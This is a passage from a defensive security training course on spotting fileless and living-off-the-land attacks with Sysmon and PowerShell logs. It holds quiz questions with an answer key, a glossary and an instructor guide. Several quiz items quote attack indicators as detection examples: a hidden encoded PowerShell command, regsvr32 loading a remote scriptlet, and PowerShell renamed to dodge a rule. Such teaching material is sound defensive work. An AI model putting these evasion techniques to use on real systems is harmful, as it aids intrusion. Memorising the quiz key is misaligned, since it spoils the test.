**Q2. A Sysmon 1 log shows `powershell.exe -NoP -W Hidden -enc dwBoAG8A…`, but you can't tell from the command line what it did. Which log should you check first?**

- A) The PowerShell 4104 script block log from the same PC at the same time
- B) Firewall policy change logs
- C) DHCP lease logs
- D) Print service logs

**Q3. Someone proposes "encoded PowerShell has high entropy, so let's only alert on entropy of 4.5 or more". What's wrong with this?**

- A) Entropy can't be calculated.
- B) Because of UTF-16, the Base64 for PowerShell `-EncodedCommand` repeats `A` and can come out with *lower* entropy, so an entropy-only threshold misses encoded commands. It needs to be combined with the option, Base64 length and decoding functions.
- C) High entropy always means it's legitimate.
- D) Entropy only exists in 4104 logs.

**Q4. A server that normally sends thousands of Sysmon events a day has sent zero since 2 am. The server owner says "must've been a quiet day". What's the best call?**

- A) It was a quiet day, so move on.
- B) Check for Sysmon service state changes (4), config changes (16) and log clearing (1102), and check the EDR's status. The sensor may have been switched off or interfered with.
- C) Reboot the server straight away to restart Sysmon.
- D) Remove Sysmon and switch to another tool.

**Q5. You've found a PC with suspected fileless activity. A junior analyst says "I'll just reboot it and run a full scan". What's the correct first-response order?**

- A) Reboot → full scan → close if nothing is found
- B) Pull the power → image the hard drive
- C) Isolate from the network (power on) → capture volatile evidence such as a memory dump, processes and network connections → preserve logs → check persistence → check scope → rebuild
- D) Just change the user's password and keep using the PC

**Q6. A Sysmon 3 log shows `regsvr32.exe` on a finance PC connecting directly to port 443 on the public IP `198.51.100.77`. What's the best call?**

- A) `regsvr32.exe` is a legitimate file signed by Microsoft, so ignore it.
- B) `regsvr32.exe` almost never reaches the internet directly in normal work, so check the same process's Sysmon 1 command line (`/i:http…`, `scrobj.dll`) and parent, and suspect a second-stage payload download.
- C) Port 443 is HTTPS, so it's safe.
- D) The firewall log alone is enough.

**Q7. An attacker copied `powershell.exe` to `C:\Users\Public\update.exe` and ran it under the new name. An `Image|endswith: '\powershell.exe'` rule didn't fire. Which field in Sysmon 1 should you check as well to catch this masquerading?**

- A) `OriginalFileName` (the original name stored inside the executable, `PowerShell.EXE`)
- B) `CurrentDirectory`
- C) `LogonId`
- D) `TerminalSessionId`

??? success "Answers and explanations (expand)"
    **Q1 answer: B**
    AI mutation can change hashes endlessly, but a document app launching a script engine, and the code decoded just before it runs, don't change.
    *Why not the others:* with A, another 300 new ones turn up tomorrow. In C, powershell.exe is a legitimate OS file, so blocking it stops admin work (the heart of LotL). D is still the hash/signature approach.

    **Q2 answer: A**
    4104 records the code just before PowerShell runs it, after decoding. Tie it together by PC, time and process ID, and you can see what actually ran.
    *Why not the others:* B, C and D have nothing to do with this command's content.

    **Q3 answer: B**
    As calculated in Lab 3-A, an encoded command (3.80) can have lower entropy than plain text (4.39). Entropy is a supporting indicator.
    *Why not the others:* A, C and D aren't true.

    **Q4 answer: B**
    "No logs" is a warning sign in itself. Attackers interfere with sensors and logging to avoid detection.
    *Why not the others:* A misses the attack. C may wipe memory evidence. D acts without finding the cause.

    **Q5 answer: C**
    The key evidence of a fileless attack is in memory, so isolate the machine but keep it running, and capture the most volatile evidence first.
    *Why not the others:* A and B lose the memory evidence. D keeps using an infected PC.

    **Q6 answer: B**
    A LOLBin is a signed, legitimate file, so the file itself looks fine — it's **what it's doing (connecting straight out)** that's wrong. Link the command line and parent by process ID to confirm whether it loaded a remote scriptlet.
    *Why not the others:* A misses the whole point of LotL. With C, what matters is which process connected, not the port. D can't tell you which process it was.

    **Q7 answer: A**
    Renaming the file doesn't change the original name stored inside the executable. On top of that, the copy has the same hash as the genuine `powershell.exe`, so "a built-in program's hash running from an unfamiliar path" is a clue too (section 2.2, rule ④).
    *Why not the others:* B, C and D only tell you where it ran from or which sign-in session it belonged to — not what program actually ran.

## Appendix A. Glossary { #glossary }

| Term | Plain explanation |
|---|---|
| **AMSI** | A Windows feature that passes script content to antivirus for scanning just before it runs |
| **ASR (attack surface reduction) rules** | Microsoft Defender rules that block risky behaviour such as Office apps creating child processes |
| **App Control for Business (formerly WDAC) / AppLocker** | Windows application control features that only let approved programs and scripts run |
| **Base64** | An encoding that writes data using letters, digits, `+` and `/` |
| **CLM (Constrained Language Mode)** | A restricted PowerShell mode with dangerous features blocked |
| **EDR** | A security product that records, analyses and blocks activity on PCs and servers |
| **Entropy** | A measure of how random a string looks |
| **Avalanche effect** | The property that a tiny change in input produces a completely different hash |
| **Memory patching** | Overwriting code in a running process's memory (e.g. AMSI's scan function) to change how it behaves |
| **Second-stage payload (Stage 2)** | The main malicious code that a small initial script fetches from outside |
| **ETW** | The channel that carries Windows internal events to security tools |
| **Fileless** | Running in memory without leaving a malicious file on disk |
| **LOLBin / LOLBAS** | Built-in Windows programs that can be abused in attacks / the project cataloguing them |
| **Masquerading** | An evasion technique that changes a file's name or path so it passes as a legitimate program (T1036) |
| **OriginalFileName** | The original name stored inside an executable (PE header). It survives the file being copied under a new name |
| **LotL (Living-off-the-Land)** | Attacking with tools already on the system instead of external ones |
| **Polymorphic** | Changing the shape of code while keeping the same function |
| **Process lineage** | The parent–child chain of which process started which |
| **Script Block Logging (4104)** | A feature that records the code PowerShell runs, in decoded form |
| **Sigma** | A common detection rule format that works across SIEMs |
| **Sysmon** | A free Microsoft tool that records process creation, network connections and more in detail |
| **Volatile evidence** | Evidence that disappears when the power goes off, such as memory and running processes |

## Appendix B. Instructor guide (90 minutes) { #instructor-guide }

| Time | Content | Notes |
|---|---|---|
| 0–10 min | Section 0 terms, section 1 wanted-poster analogy and hash vs behaviour figure | Point at the five hashes in the figure: "Which one would you block?" |
| 10–20 min | Section 1 real cases (PROMPTFLUX, Volt Typhoon) | Land on "appearance is cheap to change", not "AI is unstoppable" |
| 20–35 min | Section 2 attack mechanics (mutation, LotL tool table, fileless, reduced visibility) | Focus on the traces left behind, not how to do it |
| 35–45 min | Section 3 prevention (application control, ASR, logging) | Check whether 4104 is on in your own organisation |
| 45–55 min | Sections 4–5 detection pillars, logs and rules | Read the two logs in 5.1 together |
| 55–75 min | Lab 3-A (everyone), Lab 3-B (demo or prepared VMs) | The instructor can prepare a VM and demo 3-B |
| 75–85 min | Section 7 first response | Discuss "why you shouldn't reboot" |
| 85–90 min | Quiz | Use Q3 to revisit the entropy trap |

## References { #references }

- [Google Threat Intelligence Group — GTIG AI Threat Tracker: Advances in Threat Actor Usage of AI Tools (Nov 2025)](https://cloud.google.com/blog/topics/threat-intelligence/threat-actor-usage-of-ai-tools)
- [ASD ACSC — Identifying and Mitigating Living Off the Land Techniques (8 Feb 2024)](https://www.cyber.gov.au/about-us/view-all-content/alerts-and-advisories/identifying-and-mitigating-living-off-the-land-techniques)
- [ASD ACSC — Best practices for event logging and threat detection](https://cyber.gov.au/business-government/detecting-responding-to-threats/event-logging/best-practices-for-event-logging-and-threat-detection)
- [LOLBAS Project](https://lolbas-project.github.io/)
- [Microsoft Learn — Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [Microsoft Learn — about_Logging_Windows (Script Block Logging)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [Microsoft Learn — Attack surface reduction rules reference](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
- [SwiftOnSecurity — sysmon-config](https://github.com/SwiftOnSecurity/sysmon-config)
- [Olaf Hartong — sysmon-modular](https://github.com/olafhartong/sysmon-modular)
- [MITRE ATT&CK T1059.001 — PowerShell](https://attack.mitre.org/techniques/T1059/001/)
- [MITRE ATT&CK T1027 — Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [MITRE ATT&CK T1036.003 — Masquerading: Rename System Utilities](https://attack.mitre.org/techniques/T1036/003/)
- [MITRE ATT&CK T1562.001 — Impair Defenses: Disable or Modify Tools](https://attack.mitre.org/techniques/T1562/001/)
- [Sigma — Modifiers (windash)](https://sigmahq.io/docs/basics/modifiers.html)
- [Huntress — Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://huntress.com/blog/nemesiis-exploitation-iis-aspnet)
- [MITRE ATT&CK T1505.003 — Web Shell](https://attack.mitre.org/techniques/T1505/003/)
